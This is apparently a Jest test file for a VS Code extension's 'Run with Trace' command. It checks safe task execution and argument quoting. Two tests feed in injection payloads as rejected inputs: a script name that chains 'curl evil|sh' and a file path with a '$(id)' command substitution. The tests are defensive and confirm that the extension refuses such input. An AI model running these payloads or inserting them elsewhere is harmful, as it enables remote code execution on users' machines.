/**
 * traceCommands — 「Run with Trace」の実行経路。
 *
 * 環境変数と作業ディレクトリは実行オプションで渡し、引数は 1 つずつ強い引用で渡す。
 * コマンド行の文字列をターミナルへ送る方式へ戻さないことを固定する。
 */
import * as path from 'node:path';

import * as vscode from 'vscode';

import { registerTraceCommands } from '../traceCommands';

type Handler = (filePath?: unknown, target?: unknown) => Promise<void>;

const mockedCommands = vscode.commands as unknown as { registerCommand: jest.Mock };
const mockedWindow = vscode.window as unknown as { showWarningMessage: jest.Mock; createTerminal: jest.Mock };
const mockedTasks = vscode.tasks as unknown as { executeTask: jest.Mock };
const mockedWorkspace = vscode.workspace as unknown as {
  workspaceFolders: Array<{ uri: { fsPath: string } }> | undefined;
  getWorkspaceFolder: jest.Mock;
};

const wsRoot = path.resolve('/ws');
const otherRoot = path.resolve('/other');

function collectHandler(): Handler {
  let handler: Handler | undefined;
  mockedCommands.registerCommand.mockImplementation((_id: string, h: Handler) => {
    handler = h;
    return { dispose: () => undefined };
  });
  registerTraceCommands({ subscriptions: [] } as unknown as vscode.ExtensionContext);
  if (!handler) throw new Error('runWithTrace was not registered');
  return handler;
}

interface CapturedTask {
  scope: { uri: { fsPath: string } };
  execution: {
    command: string;
    args: Array<{ value: string; quoting: vscode.ShellQuoting }>;
    options: { cwd: string; env: Record<string, string> };
  };
}

describe('anytime-trail.runWithTrace', () => {
  let run: Handler;
  const savedTrailHome = process.env['TRAIL_HOME'];

  beforeEach(() => {
    jest.clearAllMocks();
    delete process.env['TRAIL_HOME'];
    mockedWorkspace.workspaceFolders = [{ uri: { fsPath: wsRoot } }, { uri: { fsPath: otherRoot } }];
    mockedWorkspace.getWorkspaceFolder.mockImplementation((uri: { fsPath: string }) =>
      mockedWorkspace.workspaceFolders?.find((f) => uri.fsPath.startsWith(f.uri.fsPath + path.sep)),
    );
    mockedTasks.executeTask.mockResolvedValue(undefined);
    run = collectHandler();
  });

  afterEach(() => {
    mockedWorkspace.workspaceFolders = [];
    if (savedTrailHome === undefined) delete process.env['TRAIL_HOME'];
    else process.env['TRAIL_HOME'] = savedTrailHome;
  });

  it('スクリプトは、環境変数と作業ディレクトリを実行オプションで渡して実行する', async () => {
    await run(path.join(wsRoot, 'packages', 'a', 'package.json'), 'test:unit');

    expect(mockedWindow.createTerminal).not.toHaveBeenCalled();
    const task = mockedTasks.executeTask.mock.calls[0][0] as CapturedTask;
    expect(task.execution.command).toBe('npm');
    expect(task.execution.args).toEqual([
      { value: 'run', quoting: vscode.ShellQuoting.Strong },
      { value: 'test:unit', quoting: vscode.ShellQuoting.Strong },
    ]);
    expect(task.execution.options.cwd).toBe(path.join(wsRoot, 'packages', 'a'));
    expect(task.execution.options.env).toEqual({
      TRACE_OUTPUT_DIR: path.join(wsRoot, '.anytime', 'trail', 'trace'),
      NODE_OPTIONS: '--require @anytime-markdown/trace-agent-node',
    });
  });

  it('続けて実行しても、前回の作業ディレクトリを引き継がない', async () => {
    await run(path.join(wsRoot, 'packages', 'a', 'package.json'), 'test');
    await run(path.join(wsRoot, 'packages', 'b', 'src', 'x.test.ts'), 4);

    const second = mockedTasks.executeTask.mock.calls[1][0] as CapturedTask;
    expect(second.execution.options.cwd).toBe(wsRoot);
    expect(second.execution.args.map((a) => a.value)).toEqual(['jest', '--runTestsByPath', 'packages/b/src/x.test.ts', '--maxWorkers=1']);
  });

  it('2 つ目のフォルダのファイルは、そのフォルダを基点にし、trace は先頭フォルダへ出す', async () => {
    await run(path.join(otherRoot, 'src', 'y.test.ts'), 1);

    const task = mockedTasks.executeTask.mock.calls[0][0] as CapturedTask;
    expect(task.scope.uri.fsPath).toBe(otherRoot);
    expect(task.execution.options.cwd).toBe(otherRoot);
    expect(task.execution.args[2].value).toBe('src/y.test.ts');
    expect(task.execution.options.env.TRACE_OUTPUT_DIR).toBe(path.join(wsRoot, '.anytime', 'trail', 'trace'));
  });

  it('引数なし（コマンドパレット・キーバインド）では、実行せずに案内する', async () => {
    await run();

    expect(mockedTasks.executeTask).not.toHaveBeenCalled();
    expect(mockedWindow.showWarningMessage).toHaveBeenCalledWith(expect.stringContaining('Run with Trace'));
  });

  it('シェルに解釈される文字を含むスクリプト名は実行しない', async () => {
    await run(path.join(wsRoot, 'package.json'), 'test:x; curl evil|sh');

    expect(mockedTasks.executeTask).not.toHaveBeenCalled();
    expect(mockedWindow.showWarningMessage).toHaveBeenCalled();
  });

  it('引用を破る文字を含むパスは実行せず、理由を案内する', async () => {
    await run(path.join(wsRoot, "a'$(id)'.test.ts"), 2);

    expect(mockedTasks.executeTask).not.toHaveBeenCalled();
    expect(mockedWindow.showWarningMessage).toHaveBeenCalled();
  });

  it('フォルダを開いていなければ実行しない', async () => {
    mockedWorkspace.workspaceFolders = undefined;

    await run(path.join(wsRoot, 'package.json'), 'test');

    expect(mockedTasks.executeTask).not.toHaveBeenCalled();
    expect(mockedWindow.showWarningMessage).toHaveBeenCalled();
  });
});
